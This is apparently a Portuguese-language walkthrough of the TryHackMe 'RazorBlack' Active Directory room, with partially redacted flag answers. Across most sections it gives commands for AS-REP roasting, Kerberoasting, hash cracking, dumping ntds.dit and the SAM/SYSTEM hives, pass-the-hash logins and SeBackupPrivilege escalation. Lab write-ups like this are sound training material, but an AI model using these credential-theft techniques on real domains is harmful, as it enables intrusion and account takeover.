# RazorBlack

[Sala na TryHackMe](https://tryhackme.com/room/raz0rblack) · Challenge · Active Directory, Kerberos e SeBackupPrivilege

## Pergunta 1 - Domínio

Inicie apenas a Lab Machine e use a Kali local pela VPN. Faça `nmap -sC -sV -p- <IP>`; leia o domínio no reconhecimento de SMB/Kerberos e confirme-o com `nxc smb <IP>`. Adicione o FQDN do controlador ao `/etc/hosts` se a VPN não o resolver.

Resposta: `raz...`

## Pergunta 2 - Flag de Steven

Enumere NFS com `showmount -e <IP>`. Monte a exportação `/users` temporariamente e liste os arquivos. O texto da conta de Steven contém sua flag; a planilha ao lado ajuda a formar a lista de usuários usada nas próximas etapas.

```bash
sudo mkdir -p /mnt/razorblack-users
sudo mount -t nfs <IP>:/users /mnt/razorblack-users
sudo ls -la /mnt/razorblack-users
sudo cat /mnt/razorblack-users/<ARQUIVO_DE_STEVEN>
```

Resposta: `THM{ab5...}`

## Preparação para as contas do domínio

Copie a planilha NFS para a Kali e derive nomes de login a partir do padrão observado em Steven. Requisite AS-REPs para a lista, sem testar senhas no controlador, e recupere a senha do usuário que não exige pré-autenticação:

```bash
impacket-GetNPUsers <DOMINIO>/ -dc-ip <IP> -usersfile usuarios.txt -request -outputfile asrep.hash
john --wordlist=/usr/share/wordlists/rockyou.txt asrep.hash
```

Com essa conta, enumere usuários pelo RID e verifique quais exigem troca de senha. Altere somente a conta indicada pelo próprio laboratório com `smbpasswd -r <IP> -U <USUARIO>`. Depois entre no compartilhamento `trash` com essa conta e baixe o chat log e o ZIP mencionados nele.

## Pergunta 3 - Senha do ZIP

No chat log do compartilhamento, identifique o arquivo compactado. Extraia seu hash com `zip2john <ARQUIVO>.zip > zip.hash`, teste a wordlist com `john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash` e confirme a senha com `john --show zip.hash`. Descompacte o arquivo na Kali.

Resposta: `ele...`

## Pergunta 4 - Hash de Ljudmila

O ZIP contém uma base `ntds.dit` e a hive `SYSTEM`. Extraia os hashes offline com `impacket-secretsdump -system <SYSTEM> -ntds <NTDS.DIT> LOCAL > hashes.txt`. Procure a linha da conta de Ljudmila e copie apenas o campo NTLM, após o campo LM.

Resposta: `f22...`

## Pergunta 5 - Flag de Ljudmila

Use o hash NTLM encontrado para entrar por WinRM como a própria usuária. No perfil dela, abra o XML de credencial **nessa sessão PowerShell**, pois a proteção depende do contexto da conta. Leia `GetNetworkCredential().Password` do objeto importado e envie a flag obtida.

```bash
evil-winrm -i <IP> -u <USUARIO_LJUDMILA> -H <HASH_NTLM>
```

```powershell
$cred = Import-Clixml C:\Users\<USUARIO>\<ARQUIVO>.xml
$cred.GetNetworkCredential().Password
```

Resposta: `THM{694...}`

## Pergunta 6 - Senha de Xyan1d3

Com a conta de Ljudmila, requisite os tickets de serviço por `impacket-GetUserSPNs` usando o hash dela em `-hashes`. Identifique o SPN de Xyan1d3, salve o TGS e teste-o offline com `john` no formato `krb5tgs`. Confirme a senha revelada antes do próximo login.

```bash
impacket-GetUserSPNs '<DOMINIO>/<USUARIO_LJUDMILA>' -dc-ip <IP> \
  -hashes ':<HASH_NTLM>' -request -outputfile tgs.hash
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt tgs.hash
john --show --format=krb5tgs tgs.hash
```

Resposta: `cya...`

## Pergunta 7 - Flag de Xyan1d3

Entre por WinRM como Xyan1d3 com a senha recuperada. No diretório dessa conta, importe o XML de credencial na própria sessão e leia a propriedade de senha, como na pergunta 5.

```bash
evil-winrm -i <IP> -u <USUARIO_XYAN> -p '<SENHA_RECUPERADA>'
```

Resposta: `THM{62c...}`

## Pergunta 8 - Flag root

Em Xyan1d3, execute `whoami /priv` e confirme `SeBackupPrivilege`. Salve temporariamente as hives `SAM` e `SYSTEM` com `reg save`, transfira-as à Kali e extraia o hash de Administrator com `impacket-secretsdump -sam <SAM> -system <SYSTEM> LOCAL`. Entre por WinRM com pass-the-hash. No perfil administrativo, leia `root.xml` e decodifique o campo hexadecimal para obter a flag.

```powershell
reg save HKLM\SAM C:\Users\Public\sam.hive
reg save HKLM\SYSTEM C:\Users\Public\system.hive
```

```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
evil-winrm -i <IP> -u Administrator -H <HASH_ADMIN>
```

Resposta: `THM{1b4...}`

## Pergunta 9 - Flag de Tyson

Ainda como Administrator, examine o perfil de Tyson e liste inclusive arquivos com extensões inesperadas. Abra o arquivo indicado nessa pasta como texto; a flag está em seu conteúdo, apesar da extensão executável.

Resposta: `THM{514...}`

## Pergunta 10 - Segredo completo

No host, abra `C:\Program Files\Top Secret` e transfira a imagem para visualização local. Leia o texto do segredo nela, preservando a pontuação ao responder.

Resposta: `:...`

## Pergunta 11 - Gostou do cookie?

Confira `cookie.json` no perfil administrativo e a pergunta de confirmação final da sala. Responda ao texto, sem inserir outra flag.

Resposta: `Y...`

Desmonte a exportação NFS, encerre a Lab Machine e apague da Kali as cópias temporárias de hives, tickets, ZIP e credenciais.

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
